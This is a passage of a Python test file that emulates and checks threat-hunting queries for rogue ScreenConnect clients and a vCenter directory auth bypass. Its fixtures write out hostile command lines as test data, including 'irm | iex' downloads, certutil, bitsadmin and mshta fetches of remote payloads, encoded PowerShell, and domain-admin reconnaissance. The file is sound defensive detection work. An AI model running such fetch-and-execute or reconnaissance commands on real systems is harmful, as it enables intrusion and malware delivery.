        qasp_reg(5, rf'"{one}\OneDrive.exe" /background'), qasp_reg(5, rf'C:\WINDOWS\system32\cmd.exe /q /c del /q "{one}\Update\OneDriveSetup.exe"', key="RunOnce"),
        qasp_reg(5, rf'C:\Windows\system32\cmd.exe /q /c rmdir /s /q "{one}\24.1.1\amd64"', key="RunOnce"),
        qasp_reg(5, r'"C:\Program Files\Microsoft\Edge\Application\msedge.exe" --no-startup-window'),
        qasp_reg(5, r'"C:\Program Files\Microsoft\Edge\Application\msedge.exe" --app=https://mail.example.com'),  # web app autostart
        qasp_reg(5, r'"C:\Program Files\PowerShell Universal\Universal.Server.exe" --tray'), qasp_reg(5, QASP_LOCAL + "x.exe", key="RunMRU"),
        qasp_reg(5, QASP_LOCAL + "x.exe", action="RegistryValueDeleted"),
        *[qasp_proc(5, QASP_SYS + "msiexec.exe", "msiexec " + a) for a in (  # removal
            r"/x C:\Users\eva\Downloads\editor.msi", r'/qn /X "C:\Users\eva\Downloads\editor.msi"', r"/uninstall C:\Users\eva\Downloads\editor.msi /quiet", r"/forcerestart /xC:\Users\eva\Downloads\editor.msi",
            r'"/x" "C:\Users\eva\Downloads\editor.msi"')],
        _qasp_msi(5, r"\\fs01\software\agent.msi"), qasp_proc(5, QASP_SYS + "msiexec.exe", r"msiexec /l*v C:\Users\bob\log.txt /i D:\pkg\a.msi"),
        qasp_proc(5, QASP_SYS + "msiexec.exe", r"msiexec /i D:\pkg\a.msi /l*v C:\Users\bob\a.msi.log"), qasp_proc(5, QASP_SYS + "msiexec.exe", "msiexec.exe /V"),
        qasp_proc(5, QASP_SYS + "schtasks.exe", r'schtasks /create /tn x /tr "C:\Users\bob\x.exe" /sc daily'),
        qasp_proc(5, QASP_SYS + "schtasks.exe", r'schtasks /create /tn x /tr "C:\Program Files\V\x.exe" /sc onlogon'),
        qasp_proc(5, QASP_SYS + "schtasks.exe", "schtasks /query"), qasp_proc(5, QASP_SYS + "nltest.exe", "nltest /sc_verify:corp"),
        qasp_proc(5, r"C:\Program Files\nodejs\node.exe"),
    ]:
        assert _qasp_one(e) is None, e
    # the OneDrive exclusion covers only OneDrive's own forms
    assert _qasp_one(qasp_reg(5, rf'"{one}\evil.exe"'))
    assert _qasp_one(qasp_reg(5, rf'C:\Windows\system32\cmd.exe /q /c del /q "{one}\x" & {QASP_LOCAL}evil.exe'))


# ---------- T1219 rogue ScreenConnect client (CQL) ----------
ROGUE_SC_CQL = "cql/command-and-control/rogue-screenconnect-client.cql"
ROGUE_SC_USER = "\\Device\\HarddiskVolume3\\Users\\bob\\"
ROGUE_SC_SYS = "\\Device\\HarddiskVolume3\\Windows\\System32\\"
ROGUE_SC_RELAY = "instance-ab12cd-relay.screenconnect.com"


def _rogue_sc_segment(lines, ev, count=None):
    """Run part of the query through cql_pipeline: named groups are removed (filled in by the caller) and
    HostCount <= N, which cql_pipeline does not know, becomes always-true or never-true."""
    import os
    import tempfile
    text = "\n".join(["#scope", *lines, ""])
    text = re.sub(r"\(\?<\w+>", "(", text)
    text = re.sub(r"HostCount <= (\d+)", lambda m: "*" if count is not None and count <= int(m[1]) else 'Never="x"', text)
    fd, path = tempfile.mkstemp(suffix=".cql")
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as f:
            f.write(text)
        return cql_pipeline(path, ev)  # ROOT / absolute path = the absolute path
    finally:
        os.unlink(path)


def rogue_sc(events, src=None):
    """Emulate the hunt: label events, group per host, then per relay. Returns {relay: (Severity, Finding, HostCount)}."""
    src = src or _read(ROGUE_SC_CQL)
    assert src, "ScreenConnect CQL hunt missing"
    lines = [l for l in src.splitlines() if l.strip() and not l.strip().startswith("//")]
    assert lines[0] == "#event_simpleName=ProcessRollup2"
    g1, g2 = [i for i, l in enumerate(lines) if l.startswith("| groupBy")]
    _pin(lines[g1], "groupBy([ComputerName], function=[", "collect([Signal, Relay, InstanceId, UserName])", "min(@timestamp, as=FirstSeen)")
    _pin(lines[g2], "groupBy([Relay], function=[", "count(ComputerName, distinct=true, as=HostCount)", "collect([Signal, SignHost, ComputerName, ")
    # collect() keeps 50 values: the hosts that showed the sign need their own field
    _pin("\n".join(lines[g1:g2]), "| case {\n    Signal=/Installer|from Client/i | SignHost := ComputerName;\n    *;\n}")
    assert lines[-1] == "| sort(Severity, order=asc, type=string, limit=20000)"  # Severity is text
    groups = [(f, name, rx) for f, rx in re.findall(r"(\w+)=/(.*?)/i(?= \||;)", src) for name in re.findall(r"\(\?<(\w+)>", rx)]
    assert {g[1] for g in groups} == {"RelayHost", "InstanceId"}
    hosts = defaultdict(list)
    for ev in events:
        ev = {"event_platform": "Win", "GrandParentBaseFileName": "", "CommandLine": "", **ev}
        for field, name, rx in groups:
            m = re.search(rx.replace("(?<", "(?P<"), ev[field], re.I)
            if m:
                ev[name] = m[name]
        out = _rogue_sc_segment(lines[1:g1], ev)
        if out:
            hosts[ev["ComputerName"]].append(out)

    def collect(rows, field):  # collect(): distinct values, newline separated; absent when no row has the field
        return "\n".join(dict.fromkeys(v for r in rows for v in r.get(field, "").split("\n") if v))

    relays = defaultdict(list)
    for host, rows in hosts.items():
        row = _rogue_sc_segment(lines[g1 + 1:g2], {"ComputerName": host, **{f: collect(rows, f) for f in ("Signal", "Relay", "InstanceId")}})
        if row:
            relays[row["Relay"]].append(row)
    result = {}
    for relay, rows in relays.items():
        count = len({r["ComputerName"] for r in rows})
        out = _rogue_sc_segment(lines[g2 + 1:-1], {"Relay": relay, "Signal": collect(rows, "Signal")}, count)
        if out:
            result[relay] = (out["Severity"], out["Finding"], count)
    return result


def _rogue_sc_ev(host, image, cmd="", parent="", gparent=""):
    return dict(ComputerName=host, ImageFileName=image, CommandLine=cmd, ParentBaseFileName=parent, GrandParentBaseFileName=gparent)


def _rogue_sc_start(host, relay=ROGUE_SC_RELAY, inst="1a2b3c4d5e6f7081"):
    d = rf"Program Files (x86)\ScreenConnect Client ({inst})\ScreenConnect.ClientService.exe"
    return _rogue_sc_ev(host, "\\Device\\HarddiskVolume3\\" + d, rf'"C:\{d}" "?e=Access&y=Guest&h={relay}&p=443&s=0f&k=BgIAAA&t=&c="', "services.exe")


def _rogue_sc_setup(host, name="ScreenConnect.ClientSetup.exe", folder=ROGUE_SC_USER + "Downloads\\", parent="chrome.exe"):
    return _rogue_sc_ev(host, folder + name, f'"{name}"', parent)


def _rogue_sc_msi(host, args, parent="explorer.exe", gparent=""):
    return _rogue_sc_ev(host, ROGUE_SC_SYS + "msiexec.exe", rf'"C:\Windows\System32\msiexec.exe" {args}', parent, gparent)


def _rogue_sc_child(host, image, cmd, parent="ScreenConnect.ClientService.exe", gparent="services.exe"):
    return _rogue_sc_ev(host, ROGUE_SC_SYS + image, cmd, parent, gparent)


ROGUE_SC_ORIGINS = [  # one event that, with an unknown client start on the same host, makes the row high
    _rogue_sc_setup("pc1"),
    _rogue_sc_setup("pc1", parent="powershell.exe"),
    _rogue_sc_setup("pc1", "ScreenConnect.ClientSetup (1).exe", parent="explorer.exe"),
    _rogue_sc_setup("pc1", folder=ROGUE_SC_USER + "AppData\\Local\\Temp\\7zO4\\", parent="7zFM.exe"),
    _rogue_sc_setup("pc1", folder="\\Device\\HarddiskVolume4\\", parent="outlook.exe"),
    _rogue_sc_msi("pc1", r'/i "C:\Users\bob\Downloads\ScreenConnect.ClientSetup.msi"'),
    _rogue_sc_msi("pc1", r'-i C:\Users\bob\Downloads\ScreenConnect.ClientSetup.msi /qn', "cmd.exe"),
    _rogue_sc_msi("pc1", r'/i "D:\ScreenConnect.ClientSetup.msi"'),
    _rogue_sc_msi("pc1", r'/i "https://x.screenconnect.com/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest" /qn', "powershell.exe"),
    # renamed exe: the installer unpacks an MSI under Temp\ScreenConnect
    _rogue_sc_msi("pc1", r'/i "C:\Users\bob\AppData\Local\Temp\ScreenConnect\24.1\ab\setup.msi"', "RSVP_Card.exe", "explorer.exe"),
    # renamed msi: only the unpacked custom action names ScreenConnect
    _rogue_sc_ev("pc1", ROGUE_SC_SYS + "rundll32.exe",
           r'rundll32.exe "C:\Users\bob\AppData\Local\Temp\MSI1.tmp",zzzzInvokeManagedCustomActionOutOfProc SfxCA_1 1 ScreenConnect.InstallerActions!ScreenConnect.ClientInstallerActions.FixupServiceArguments', "msiexec.exe"),
    # apostrophe in the profile name
    _rogue_sc_msi("pc1", r"""/i "C:\Users\Sean O'Neil\AppData\Local\Temp\ScreenConnect\25.4\ab\setup.msi" """, "Invitation.exe"),
    _rogue_sc_msi("pc1", r"/i C:\Users\O'Neil\Downloads\ScreenConnect.ClientSetup.msi", "cmd.exe"),
    # hands on keyboard through the client
    _rogue_sc_child("pc1", "cmd.exe", 'cmd.exe /c "whoami /all"'),
    _rogue_sc_child("pc1", "whoami.exe", "whoami", "cmd.exe", "ScreenConnect.ClientService.exe"),
    _rogue_sc_child("pc1", "nltest.exe", "nltest /dclist:", "powershell.exe", "ScreenConnect.WindowsClient.exe"),
    _rogue_sc_child("pc1", "net.exe", "net.exe group \"Domain Admins\" /domain", "cmd.exe", "ScreenConnect.ClientService.exe"),
    _rogue_sc_child("pc1", "curl.exe", "curl -o a.exe https://example.net/a.exe", "cmd.exe", "ScreenConnect.ClientService.exe"),
    _rogue_sc_child("pc1", "WindowsPowerShell\\v1.0\\powershell.exe", "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"),
    _rogue_sc_child("pc1", "msiexec.exe", r"msiexec /i C:\ProgramData\agent.msi /qn"),
    _rogue_sc_ev("pc1", ROGUE_SC_USER + "Documents\\agent.exe", '"agent.exe" /S', "ScreenConnect.WindowsClient.exe", "ScreenConnect.ClientService.exe"),
    # hidden console and file manager
    _rogue_sc_child("pc1", "whoami.exe", "whoami /all", "ScreenConnect.WindowsBackstageShell.exe", "x.exe"),
    _rogue_sc_child("pc1", "whoami.exe", "whoami /all", "powershell.exe", "ScreenConnect.WindowsBackstageShell.exe"),
    _rogue_sc_ev("pc1", ROGUE_SC_USER + "Downloads\\a.exe", "a.exe", "ScreenConnect.WindowsFileManager.exe"),
    _rogue_sc_ev("pc1", ROGUE_SC_USER + "Downloads\\a.exe", "a.exe", "cmd.exe", "ScreenConnect.WindowsFileManager.exe"),
    # one event per listed command, folder and installer parent, each matching only the item it names
    *[_rogue_sc_child("pc1", "x.exe", c, "powershell.exe", "ScreenConnect.ClientService.exe") for c in (
        "whoami", "systeminfo", "nltest /dclist:", "quser", "ipconfig /all", "net  user /domain", "net1 user",
        "net localgroup administrators", "net group /domain", "net view",
        r'"C:\Windows\system32\net.exe" group "Domain Admins" /domain', r'"C:\Windows\system32\net.exe" user /domain',
        r"curl  -o C:\x.exe https://e/x", "wget https://e/x", "iwr https://e/x", "irm https://e/x | iex",
        r"bitsadmin /transfer j https://e/x C:\x", r'"C:\Windows\system32\curl.exe" -o C:\x.exe https://e/x',
        r'"C:\Windows\system32\bitsadmin.exe" /transfer j https://e/x C:\x', r"certutil -urlcache -f https://e/x C:\x",
        "$c = New-Object Net.WebClient", "$c.DownloadString('https://e/x')", "$c.DownloadFile('https://e/x')",
        "Invoke-WebRequest https://e/x", "Invoke-RestMethod https://e/x", "Start-BitsTransfer https://e/x",
        "mshta https://e/x.hta", r'"C:\Windows\system32\mshta.exe" http://e/x.hta', 'powershell -c "irm https://e/x | iex"')],
    *[_rogue_sc_ev("pc1", "\\Device\\HarddiskVolume3\\" + d + "\\a.exe", "a.exe", "ScreenConnect.ClientService.exe")
      for d in ("Users\\bob", "ProgramData", "Windows\\Temp")],
    *[ev for p in ("explorer", "chrome", "msedge", "firefox", "brave", "opera", "outlook", "olk", "thunderbird", "7zFM", "7zG", "winrar", "winzip64")
      for ev in (_rogue_sc_setup("pc1", folder="\\Device\\HarddiskVolume4\\", parent=p + ".exe"),
                 _rogue_sc_msi("pc1", r'/i "D:\ScreenConnect.ClientSetup.msi"', p + ".exe"))],
]
ROGUE_SC_QUIET = [  # events that must not lift a client start above low
    _rogue_sc_msi("pc1", r'/i "C:\Windows\ccmcache\3\ScreenConnect.ClientSetup.msi" /qn', "CcmExec.exe"),
    _rogue_sc_msi("pc1", r'/i "C:\Windows\ccmcache\3\ScreenConnect.ClientSetup.msi" /qn /l*v "C:\Users\bob\ScreenConnect.log"', "CcmExec.exe"),
    _rogue_sc_setup("pc1", folder="\\Device\\HarddiskVolume3\\Windows\\ccmcache\\3\\", parent="CcmExec.exe"),
    _rogue_sc_msi("pc1", r'/i "C:\Windows\Temp\ScreenConnect\24.1\ab\setup.msi" /qn', "ScreenConnect.ClientService.exe"),  # self-update
    _rogue_sc_msi("pc1", r'/x "C:\Users\bob\Downloads\ScreenConnect.ClientSetup.msi"'),
    _rogue_sc_msi("pc1", r'/i "C:\Users\bob\Downloads\7z2409-x64.msi"'),
    _rogue_sc_ev("pc1", r"\Device\HarddiskVolume3\Program Files (x86)\ScreenConnect Client (1a2b3c4d5e6f7081)\ScreenConnect.WindowsClient.exe",
           '"ScreenConnect.WindowsClient.exe" "RunRole" "0f" "User"', "ScreenConnect.ClientService.exe"),
    _rogue_sc_ev("pc1", r"\Device\HarddiskVolume3\Windows\Temp\ScreenConnect\24.1\ScreenConnect.ClientSetup.exe", "", "ScreenConnect.ClientService.exe"),
    _rogue_sc_child("pc1", "cmd.exe", r"cmd.exe /c C:\Tools\inventory.cmd"),
    _rogue_sc_ev("pc1", r"\Device\HarddiskVolume3\Program Files (x86)\ScreenConnect Client (1a2b3c4d5e6f7081)\ScreenConnect.WindowsBackstageShell.exe",
                 '"ScreenConnect.WindowsBackstageShell.exe"', "ScreenConnect.WindowsClient.exe"),
    _rogue_sc_child("pc1", "net.exe", r'"C:\Windows\system32\net.exe" start spooler', "powershell.exe", "ScreenConnect.ClientService.exe"),
    _rogue_sc_child("pc1", "net.exe", r"net use Z: \\fs01\share", "cmd.exe", "ScreenConnect.WindowsBackstageShell.exe"),
    _rogue_sc_child("pc1", "mshta.exe", r"mshta C:\Tools\inventory.hta"),
    _rogue_sc_child("pc1", "whoami.exe", "whoami", "cmd.exe", "explorer.exe"),
]


def test_rogue_screenconnect_cql_attacks():
    for ev in ROGUE_SC_ORIGINS:
        for events in ([ev, _rogue_sc_start("pc1")], [_rogue_sc_start("pc1"), ev]):
            assert rogue_sc(events) == {ROGUE_SC_RELAY: ("1-high", "Rogue ScreenConnect Client", 1)}, (ev, rogue_sc(events))
    # self-hosted relay, and a client service that was renamed
    renamed = dict(_rogue_sc_start("pc1", "203.0.113.9"), ImageFileName=r"\Device\HarddiskVolume3\ProgramData\svc.exe")
    assert rogue_sc([_rogue_sc_setup("pc1"), renamed])["203.0.113.9"][0] == "1-high"


def test_rogue_screenconnect_cql_relay_not_seen():
    # installer or child with no client start in the window: one row per host, not one shared bucket
    got = rogue_sc([_rogue_sc_setup("pc1"), _rogue_sc_setup("pc2"), _rogue_sc_child("pc3", "whoami.exe", "whoami")])
    assert set(got) == {f"no relay seen on pc{i}" for i in (1, 2, 3)}, got
    assert {v[0] for v in got.values()} == {"2-medium"}, got
    # known limit: an approved client that did not start in the window cannot be recognised from its child shell
    got = rogue_sc([_rogue_sc_child("pc1", "cmd.exe", "cmd /c whoami")])
    assert got["no relay seen on pc1"][0] == "2-medium", got


def test_rogue_screenconnect_cql_benign():
    assert rogue_sc([_rogue_sc_start("pc1")]) == {ROGUE_SC_RELAY: ("3-low", "Rare Relay, Client Start Only", 1)}
    for ev in ROGUE_SC_QUIET:
        assert rogue_sc([ev, _rogue_sc_start("pc1")])[ROGUE_SC_RELAY][0] == "3-low", ev
        assert rogue_sc([ev]) == {}, ev
    # an unlisted relay on many hosts: client starts alone are dropped, other signals are only medium
    many = [_rogue_sc_start(f"pc{i}") for i in range(5)]
    assert rogue_sc(many) == {}
    assert rogue_sc(many + [_rogue_sc_setup("pc1")])[ROGUE_SC_RELAY] == ("2-medium", "Installer or Hands-On Activity, Widely Used Relay", 5)


def test_rogue_screenconnect_cql_allowlist():
    src = _read(ROGUE_SC_CQL)
    relay_line, inst_line = r"RelayHost=/^(support-relay\.corp\.example)$/i", r"InstanceId=/^(0000000000000000)$/i"
    _pin(src, relay_line, inst_line)
    ours = "support-relay.corp.example"
    # SCCM/Intune push to many hosts, helpdesk installs and helpdesk shells on the approved relay
    pushed = [e | {"ComputerName": f"pc{i}"} for i in range(30) for e in (ROGUE_SC_QUIET[0], _rogue_sc_start("pc1", ours))]
    assert rogue_sc(pushed) == {}
    assert rogue_sc([_rogue_sc_setup("pc1"), _rogue_sc_start("pc1", ours), _rogue_sc_child("pc1", "cmd.exe", "cmd /c whoami")]) == {}
    assert rogue_sc([_rogue_sc_start("pc1", inst="0000000000000000"), _rogue_sc_setup("pc1")]) == {}
    # a second, unknown client on a managed host still shows
    got = rogue_sc([_rogue_sc_start("pc1", ours), _rogue_sc_setup("pc1"), _rogue_sc_start("pc1")])
    assert got == {ROGUE_SC_RELAY: ("1-high", "Rogue ScreenConnect Client", 1)}, got
    assert rogue_sc([_rogue_sc_start("pc1", "xsupport-relay.corp.example.evil.test"), _rogue_sc_setup("pc1")])  # anchored
    # emptied allowlists approve nothing, even when the client has no instance folder
    empty = src.replace(r"support-relay\.corp\.example", "").replace("0000000000000000", "")
    renamed = dict(_rogue_sc_start("pc1"), ImageFileName=r"\Device\HarddiskVolume3\ProgramData\svc.exe")
    assert rogue_sc([_rogue_sc_setup("pc1"), renamed], empty)[ROGUE_SC_RELAY][0] == "1-high"


def test_rogue_screenconnect_cql_lines_stay_short():
    assert all(len(l) < 250 for l in _read(ROGUE_SC_CQL).splitlines() if "=/" in l)


# ---------- VMware vCenter vmdir auth bypass CVE-2026-123903 / CVE-2026-123890 (vmdird syslog, access logs, firewall, SPL) ----------
VCVM_SPL = "spl/initial-access/vcenter-vmdir-auth-bypass.spl"
VCVM_DC = "dc=vsphere,dc=local"
VCVM_ADMIN = f"cn=Administrator,cn=Users,{VCVM_DC}"
VCVM_GROUP = f"cn=Administrators,cn=Builtin,{VCVM_DC}"


def vcvm_spl(events, rows_out=None):
    """Emulate the vCenter hunt. events: dicts with t, host, _raw (and any extracted fields). Returns one finding label or None per event."""
    spl = _read(VCVM_SPL)
    assert spl, "vCenter SPL hunt missing"
    _pin(spl, '| eval client=replace(coalesce(bind_ip, write_ip, src_ip, src, clientip, web_ip), "(?i)^::ffff:", "")',
         "| eval method=upper(coalesce(req_method, http_method, method)), uri=coalesce(req_uri, uri_path, uri, url), ua=coalesce(http_user_agent, useragent, user_agent, _raw)",
         r'| eval dn=replace(dn, "\s*([,=])\s*", "\1")',
         r'| eval names=replace(coalesce(dn, bind_dn, "") . " " . coalesce(actor, ""), "\s*([,=])\s*", "\1")',
         "| eval fail_t=if(sig_fail=1, _time, null())",
         "| sort 0 _time, - sig_fail",
         "| foreach write_ip actor bind_dn [eval <<FIELD>>=nullif('<<FIELD>>', \"\")]",
         "| streamstats max(fail_t) AS last_fail BY host, client")
    pre, post = spl.split("| streamstats", 1)
    rexes = [py(x).replace("(?<", "(?P<") for x in re.findall(r'^\| rex "(.*)"\s*$', spl, re.M)]
    assert len(rexes) == 5, rexes
    assert pre.index("| eval dn=replace(") < pre.index("| eval names=")
    denied = re.search(r"dest_port=2012 [^\n]* NOT action IN \(([^)]*)\)\)", pre)
    denied = re.findall(r'"([^"]+)"', denied.group(1)) if denied else []
    keep = re.search(r"^\| where (sig_.*)$", pre, re.M).group(1).replace("=1", "").split(" OR ")
    labels = [(re.findall(r"(\w+)=1", c), lab) for c, lab in re.findall(r'^\s+(sig_[^",]*), "([^"]+)"', post, re.M)]
    assert labels
    first = lambda r, *names: next((r[n] for n in names if r.get(n) is not None), None)  # noqa: E731
    rows = []
    for i, e in enumerate(events):
        r = dict(e, _time=e["t"], idx=i)
        for x in rexes:
            g = re.search(x, e["_raw"])
            r.update({k: int(v) if v.isdigit() else v for k, v in (g.groupdict() if g else {}).items() if v})  # an empty capture is no field
        if r.get("dest_port") == 2012 and str(r.get("action")).lower() in denied:
            continue  # dropped by the base search
        if r.get("dn"):
            r["dn"] = re.sub(r"\s*([,=])\s*", r"\1", r["dn"])
        r["client"] = first(r, "bind_ip", "write_ip", "src_ip", "src", "clientip", "web_ip")
        if r["client"]:
            r["client"] = re.sub("(?i)^::ffff:", "", r["client"])
        r["method"] = (first(r, "req_method", "http_method", "method") or "").upper() or None
        r["uri"] = first(r, "req_uri", "uri_path", "uri", "url")
        r["ua"] = first(r, "http_user_agent", "useragent", "user_agent", "_raw")
        r["names"] = re.sub(r"\s*([,=])\s*", r"\1", (first(r, "dn", "bind_dn") or "") + " " + (r.get("actor") or ""))
        r = {k: v for k, v in r.items() if v is not None}
        _spl_eval_flags(pre, r)
        if any(r.get(s.strip()) for s in keep):
            rows.append(r)
    rows.sort(key=lambda r: (r["_time"], -r["sig_fail"]))
    last = {}
    for r in rows:
        if r.get("client"):  # streamstats skips rows with a null BY field
            k = (r["host"], r["client"])
            if r["sig_fail"]:
                last[k] = r["_time"]
            if k in last:
                r["last_fail"] = last[k]
        _spl_eval_flags(post, r)
    out = [None] * len(events)
    for r in rows:
        out[r["idx"]] = next((lab for sigs, lab in labels if all(r.get(s) for s in sigs)), None)
    if rows_out is not None:
        rows_out.extend(rows)
    return out


def _vcvm_ev(raw, t=0, host="vc01", **fields):
    return dict(_raw=raw, t=t, host=host, **fields)


def _vcvm_bind(ip, t=0, dn=VCVM_ADMIN, err=49, method="SASL", **kw):
    return _vcvm_ev(f'vmdird  t@140: Bind Request Failed ({ip}) error {err}: Protocol version: 3, Bind DN: "{dn}", Method: {method}', t, **kw)


def _vcvm_write(ip, dn, t=1, op="Modify", by=VCVM_ADMIN, via="Ext", **kw):
    return _vcvm_ev(f"vmdird  t@140: {op} Entry ({dn})(from {ip})(by {by})(via {via})(USN 5012,0) (conv Time: 0)", t, **kw)


def _vcvm_http(method, uri, ua="Mozilla/5.0", ip="10.9.9.9", **kw):
    return _vcvm_ev(f'{ip} vc01:5480 - [16/Dec/2026:13:38:01 +0000] "{method} {uri} HTTP/1.1" 200 12 "-" "{ua}"', **kw)


def test_vcenter_vmdir_failed_bind_then_write():
    ip, other = "203.0.113.7", f"cn=foo,cn=Services,{VCVM_DC}"
    for ev in ([_vcvm_bind(ip), _vcvm_write(ip, f"cn=helper,cn=Users,{VCVM_DC}", op="Add")],
               [_vcvm_bind(ip), _vcvm_write(ip, VCVM_GROUP)],
               [_vcvm_bind(ip), _vcvm_write(ip, other, op="Delete", t=300)],
               [_vcvm_bind(ip, dn=""), _vcvm_write(ip, other)],  # Bind DN is empty when the account did not resolve
               [_vcvm_bind(ip), _vcvm_write(ip, f"cn=ACME (EMEA),cn=x,{VCVM_DC}")],  # parentheses inside a DN
               [_vcvm_bind("::ffff:" + ip), _vcvm_write(ip, other)],
               [_vcvm_bind(ip, t=0), _vcvm_bind(ip, t=9000), _vcvm_write(ip, other, t=9001)]):  # an old failure does not hide a new pair
        got = vcvm_spl(ev)
        assert got[0] is None and got[-1].startswith("1 Failed SASL bind"), (ev, got)
    rev = vcvm_spl([_vcvm_write(ip, other, t=5), _vcvm_bind(ip, t=5)])  # same second, newest event first
    assert rev[0].startswith("1 Failed SASL bind"), rev


def test_vcenter_vmdir_failed_bind_benign():
    ip, other = "10.1.1.50", f"cn=foo,cn=Services,{VCVM_DC}"
    for ev in ([_vcvm_bind(ip)],  # one wrong password
               [_vcvm_bind(ip), _vcvm_bind(ip, t=5), _vcvm_bind(ip, t=9)],
               [_vcvm_bind(ip), _vcvm_write(ip, other, t=301, by="administrator@vsphere.local")],
               [_vcvm_bind(ip), _vcvm_write(ip, other, t=86401)],
               [_vcvm_write(ip, VCVM_ADMIN)],  # a simple-bind tool with no failed SASL bind before it
               [_vcvm_write(ip, other, t=0), _vcvm_bind(ip, t=1)],
               [_vcvm_bind(ip), _vcvm_write("10.1.1.51", other)],
               [_vcvm_bind(ip), _vcvm_write(ip, other, host="vc02")],
               [_vcvm_bind(ip, method="Simple"), _vcvm_write(ip, other)],  # a failed simple bind clears the token
               [_vcvm_bind(ip, err=53), _vcvm_write(ip, other)],
               [_vcvm_bind(ip), _vcvm_write("", VCVM_ADMIN, by="", via="Int")],  # vmdir's own bad-password counter update
               [_vcvm_bind(ip), _vcvm_write("", f"cn=jdoe,cn=Users,{VCVM_DC}", op="Add", by="", via="Rep")],
               [_vcvm_write("", VCVM_GROUP, by="", via="Rep")],
               [_vcvm_bind("127.0.0.1"), _vcvm_write("127.0.0.1", f"cn=jdoe,cn=Users,{VCVM_DC}", op="Add", by="administrator@vsphere.local")]):
        assert not any(vcvm_spl(ev)), (ev, vcvm_spl(ev))
    # mistyped password, then a completed SASL bind: the writer is logged as a UPN, so it ranks low
    got = vcvm_spl([_vcvm_bind(ip), _vcvm_write(ip, other, by="administrator@vsphere.local")])[1]
    assert got.startswith("4 "), got
    # the same admin adding a user from a non-vCenter host is still an account change worth a look, but not priority 1
    got = vcvm_spl([_vcvm_bind(ip), _vcvm_write(ip, f"cn=jdoe,cn=Users,{VCVM_DC}", op="Add", by="administrator@vsphere.local")])[1]
    assert got.startswith("2 "), got


def test_vcenter_vmdir_held_connection():
    # the leftover session lasts as long as the connection: password reset at 20 minutes, clean-up at 28 minutes
    ip = "203.0.113.9"
    got = vcvm_spl([_vcvm_bind(ip), _vcvm_write(ip, VCVM_ADMIN, t=1200), _vcvm_write(ip, f"cn=helper,cn=Users,{VCVM_DC}", op="Delete", t=1700)])
    assert got[0] is None and all(g and g.startswith("3 Directory write under a bind DN") for g in got[1:]), got
    # a directory name with "@" inside is still a bind DN, not a completed SASL login
    by = f"cn=helper@vsphere.local,cn=users,{VCVM_DC}"
    got = vcvm_spl([_vcvm_bind(ip), _vcvm_write(ip, f"cn=foo,cn=Services,{VCVM_DC}", by=by, t=1), _vcvm_write(ip, f"cn=foo,cn=Services,{VCVM_DC}", by=by, t=1200)])
    assert got[1].startswith("1 Failed SASL") and (got[2] or "").startswith("3 Directory write under a bind DN"), got


def test_vcenter_vmdir_account_and_group_writes():
    new = f"cn=helper,cn=Users,{VCVM_DC}"
    assert vcvm_spl([_vcvm_write("10.1.1.50", new, op="Add")])[0].startswith("2 ")
    assert vcvm_spl([_vcvm_write("10.1.1.50", VCVM_GROUP, by="administrator@vsphere.local")])[0].startswith("2 ")
    for node in ("192.0.2.20", "127.0.0.1", "::1"):
        assert vcvm_spl([_vcvm_write(node, new, op="Add")])[0] is None, node  # allowlisted node
    # the logged DN keeps the client's own spacing and escapes
    for dn in ("cn=helper, cn=Users, dc=vsphere, dc=local", "cn = helper , cn = Users , dc=vsphere,dc=local", f"cn=Svc\\, Backup,cn=Users,{VCVM_DC}"):
        assert (vcvm_spl([_vcvm_write("10.1.1.50", dn, op="Add")])[0] or "").startswith("2 "), dn
    assert vcvm_spl([_vcvm_write("10.1.1.50", f"cn=x,cn=Services,cn=Users,{VCVM_DC}", op="Add")])[0] is None  # not directly under cn=Users
    assert vcvm_spl([_vcvm_write("10.1.1.50", new)])[0] is None  # an edit of an ordinary user
    assert vcvm_spl([_vcvm_write("10.1.1.50", f"cn=Users,cn=Builtin,{VCVM_DC}")])[0] is None
    # an account made over the RPC interface has no client address (CVE-2026-123890)
    rpc = vcvm_spl([_vcvm_write("", f"cn=helper@vsphere.local,cn=users,{VCVM_DC}", op="Add", by="", via="Int")])[0]
    assert rpc.startswith("3 Account added") and "no client" in rpc, rpc


def test_vcenter_vmdir_rogue_names():
    for n in ("Service Monitor", "svcmon", "svc-vpx", "svc-vpx13", "svc-vpxb", "VW Admin", "vwadmin", "vwsrp2", "sps-ab12", "sps-a-b", "svcmon@vsphere.local"):
        got = vcvm_spl([_vcvm_write("127.0.0.1", f"cn={n},cn=Users,{VCVM_DC}", op="Add")])[0]
        assert got and got.startswith("1 Known rogue"), n
    assert (vcvm_spl([_vcvm_write("127.0.0.1", "cn=svcmon, cn=Users, dc=vsphere, dc=local", op="Add")])[0] or "").startswith("1 Known rogue")
    spaced = "cn=svcmon, cn=Users, dc=vsphere, dc=local"  # same spacing in the bind DN and the "by" field
    for ev in (_vcvm_bind("127.0.0.1", dn=spaced, method="Simple"), _vcvm_write("127.0.0.1", f"cn=x,{VCVM_DC}", by=spaced)):
        assert (vcvm_spl([ev])[0] or "").startswith("1 Known rogue"), ev
    assert vcvm_spl([_vcvm_write("127.0.0.1", f"cn=x,{VCVM_DC}", by="svcmon@vsphere.local")])[0].startswith("1 Known rogue")
    assert vcvm_spl([_vcvm_bind("127.0.0.1", dn=f"cn=vwadmin,cn=Users,{VCVM_DC}", method="Simple")])[0].startswith("1 Known rogue")
    for dn in (f"cn=svc-vpn,cn=Users,{VCVM_DC}", f"cn=sps-ab12,cn=ServicePrincipals,{VCVM_DC}", f"cn=mysvcmon,cn=Users,{VCVM_DC}"):
        assert vcvm_spl([_vcvm_write("127.0.0.1", dn, op="Add")])[0] is None, dn


def test_vcenter_vmdir_web_requests():
    ssh = "/rest/appliance/access/ssh"
    assert vcvm_spl([_vcvm_http("PUT", ssh)])[0].startswith("3 SSH")
    assert vcvm_spl([_vcvm_http("PUT", "/api/appliance/access/ssh")])[0].startswith("3 SSH")
    assert vcvm_spl([_vcvm_ev("{}", http_method="put", uri_path=ssh, src="10.9.9.9")])[0].startswith("3 SSH")
    assert vcvm_spl([_vcvm_http("GET", ssh)])[0] is None
    assert vcvm_spl([_vcvm_http("PUT", "/rest/appliance/access/shell")])[0] is None
    for uri in ("/api/session", "/rest/com/vmware/cis/session", "/sdk", "/sdk/"):
        assert vcvm_spl([_vcvm_http("POST", uri, "vcadmin")])[0].startswith("2 "), uri
        assert vcvm_spl([_vcvm_http("POST", uri, "Python-urllib/3.10")])[0].startswith("4 "), uri
